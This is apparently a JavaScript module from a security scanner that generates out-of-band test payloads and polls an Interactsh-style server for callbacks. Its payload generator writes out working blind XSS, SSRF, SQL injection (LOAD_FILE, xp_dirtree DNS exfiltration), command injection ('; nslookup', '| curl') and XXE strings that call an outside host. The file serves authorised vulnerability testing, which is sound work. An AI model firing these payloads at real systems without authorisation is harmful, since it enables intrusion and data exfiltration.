/**
 * Reticle - Out-of-Band Application Security Testing (OAST) Module
 * Integrates with external interaction servers (Interactsh-compatible) for
 * blind vulnerability detection (blind XSS, blind SSRF, blind SQLi, blind CMDi).
 */

const OASTModule = (() => {
  let _config = {
    serverUrl: "", // e.g., "https://interact.sh" or custom server
    pollInterval: 5000,
    enabled: false,
    correlationId: null,
  };

  let _interactions = [];
  let _pollTimer = null;
  let _payloads = [];

  /**
   * Configure OAST server connection.
   */
  function configure(config) {
    _config = { ..._config, ...config };
    if (!_config.correlationId) {
      _config.correlationId = generateCorrelationId();
    }
  }

  function getConfig() {
    return { ..._config };
  }

  /**
   * Generate a unique subdomain/correlation ID for this session.
   */
  function generateCorrelationId() {
    const chars = "abcdefghijklmnopqrstuvwxyz0123456789";
    let id = "ps";
    for (let i = 0; i < 12; i++) {
      id += chars[Math.floor(Math.random() * chars.length)];
    }
    return id;
  }

  /**
   * Get the interaction domain for this session.
   */
  function getInteractionDomain() {
    if (!_config.serverUrl) return null;
    const host = new URL(_config.serverUrl).hostname;
    return `${_config.correlationId}.${host}`;
  }

  /**
   * Generate OAST payloads for different vulnerability classes.
   */
  function generatePayloads(type = "all") {
    const domain = getInteractionDomain();
    if (!domain) return [];

    const payloads = [];
    const uniqueTag = Date.now().toString(36);

    if (type === "all" || type === "xss") {
      payloads.push(
        { type: "blind-xss", payload: `"><img src=http://xss-${uniqueTag}.${domain}>`, description: "Blind XSS via img src" },
        { type: "blind-xss", payload: `<script src="http://xss-${uniqueTag}.${domain}/x.js"></script>`, description: "Blind XSS via script src" },
        { type: "blind-xss", payload: `"><iframe src="http://xss-${uniqueTag}.${domain}">`, description: "Blind XSS via iframe" },
      );
    }

    if (type === "all" || type === "ssrf") {
      payloads.push(
        { type: "blind-ssrf", payload: `http://ssrf-${uniqueTag}.${domain}/`, description: "Blind SSRF HTTP" },
        { type: "blind-ssrf", payload: `https://ssrf-${uniqueTag}.${domain}/`, description: "Blind SSRF HTTPS" },
        { type: "blind-ssrf", payload: `//ssrf-${uniqueTag}.${domain}/`, description: "Blind SSRF protocol-relative" },
      );
    }

    if (type === "all" || type === "sqli") {
      payloads.push(
        { type: "blind-sqli", payload: `'; SELECT LOAD_FILE(CONCAT('\\\\\\\\','sqli-${uniqueTag}.${domain}','\\\\a'))--`, description: "Blind SQLi DNS exfil (MySQL)" },
        { type: "blind-sqli", payload: `'; EXEC master..xp_dirtree '\\\\sqli-${uniqueTag}.${domain}\\a'--`, description: "Blind SQLi DNS exfil (MSSQL)" },
      );
    }

    if (type === "all" || type === "cmdi") {
      payloads.push(
        { type: "blind-cmdi", payload: `; nslookup cmdi-${uniqueTag}.${domain}`, description: "Blind CMDi via nslookup" },
        { type: "blind-cmdi", payload: `| curl http://cmdi-${uniqueTag}.${domain}`, description: "Blind CMDi via curl" },
        { type: "blind-cmdi", payload: `\`nslookup cmdi-${uniqueTag}.${domain}\``, description: "Blind CMDi backtick nslookup" },
      );
    }

    if (type === "all" || type === "xxe") {
      payloads.push(
        { type: "blind-xxe", payload: `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://xxe-${uniqueTag}.${domain}/">]><root>&xxe;</root>`, description: "Blind XXE HTTP callback" },
      );
    }

    _payloads = payloads;
    return payloads;
  }

  /**
   * Start polling the OAST server for interactions.
   */
  function startPolling() {
    if (_pollTimer) return;
    if (!_config.serverUrl || !_config.enabled) return;

    _pollTimer = setInterval(async () => {
      await checkInteractions();
    }, _config.pollInterval);
  }

  /**
   * Stop polling.
   */
  function stopPolling() {
    if (_pollTimer) {
      clearInterval(_pollTimer);
      _pollTimer = null;
    }
  }

  /**
   * Check for new interactions on the OAST server.
   */
  async function checkInteractions() {
    if (!_config.serverUrl) return [];

    try {
      const pollUrl = `${_config.serverUrl}/poll?id=${_config.correlationId}`;
      const resp = await fetch(pollUrl, { signal: AbortSignal.timeout(10000) });

      if (resp.ok) {
        const data = await resp.json();
        const newInteractions = (data.data || data.interactions || []).map((i) => ({
          id: i.id || generateCorrelationId(),
          type: i.protocol || i.type || "unknown",
          fullId: i["full-id"] || i.fullId || "",
          remoteAddress: i["remote-address"] || i.remoteAddress || "",
          timestamp: i.timestamp || new Date().toISOString(),
          rawRequest: i["raw-request"] || i.rawRequest || "",
          rawResponse: i["raw-response"] || i.rawResponse || "",
        }));

        if (newInteractions.length > 0) {
          _interactions.push(...newInteractions);
          // Correlate with payloads
          correlateInteractions(newInteractions);
        }

        return newInteractions;
      }
    } catch (e) {
      // Polling failed silently
    }

    return [];
  }

  /**
   * Correlate received interactions with sent payloads.
   */
  function correlateInteractions(interactions) {
    const findings = [];

    for (const interaction of interactions) {
      const subdomain = interaction.fullId || "";

      // Match against our payload tags
      for (const payload of _payloads) {
        const tag = payload.payload.match(/(?:xss|ssrf|sqli|cmdi|xxe)-([a-z0-9]+)\./)?.[1];
        if (tag && subdomain.includes(tag)) {
          findings.push({
            severity: "critical",
            category: `Blind ${payload.type.replace("blind-", "").toUpperCase()} (Out-of-Band)`,
            title: `Out-of-band interaction detected: ${payload.description}`,
            description: `The OAST server received a callback confirming blind ${payload.type} exploitation.`,
            url: "",
            evidence: `Payload: ${payload.description}\nInteraction type: ${interaction.type}\nFrom: ${interaction.remoteAddress}\nTime: ${interaction.timestamp}`,
            module: "oast",
          });
          break;
        }
      }
    }

    return findings;
  }

  /**
   * Get all recorded interactions.
   */
  function getInteractions() {
    return [..._interactions];
  }

  /**
   * Clear interactions.
   */
  function clear() {
    _interactions = [];
    _payloads = [];
  }

  /**
   * Quick check: Is OAST configured and ready?
   */
  function isReady() {
    return _config.enabled && _config.serverUrl && _config.correlationId;
  }

  function isPolling() {
    return _pollTimer !== null;
  }

  return {
    configure,
    getConfig,
    generateCorrelationId,
    getInteractionDomain,
    generatePayloads,
    startPolling,
    stopPolling,
    checkInteractions,
    getInteractions,
    correlateInteractions,
    clear,
    isReady,
    isPolling,
  };
})();
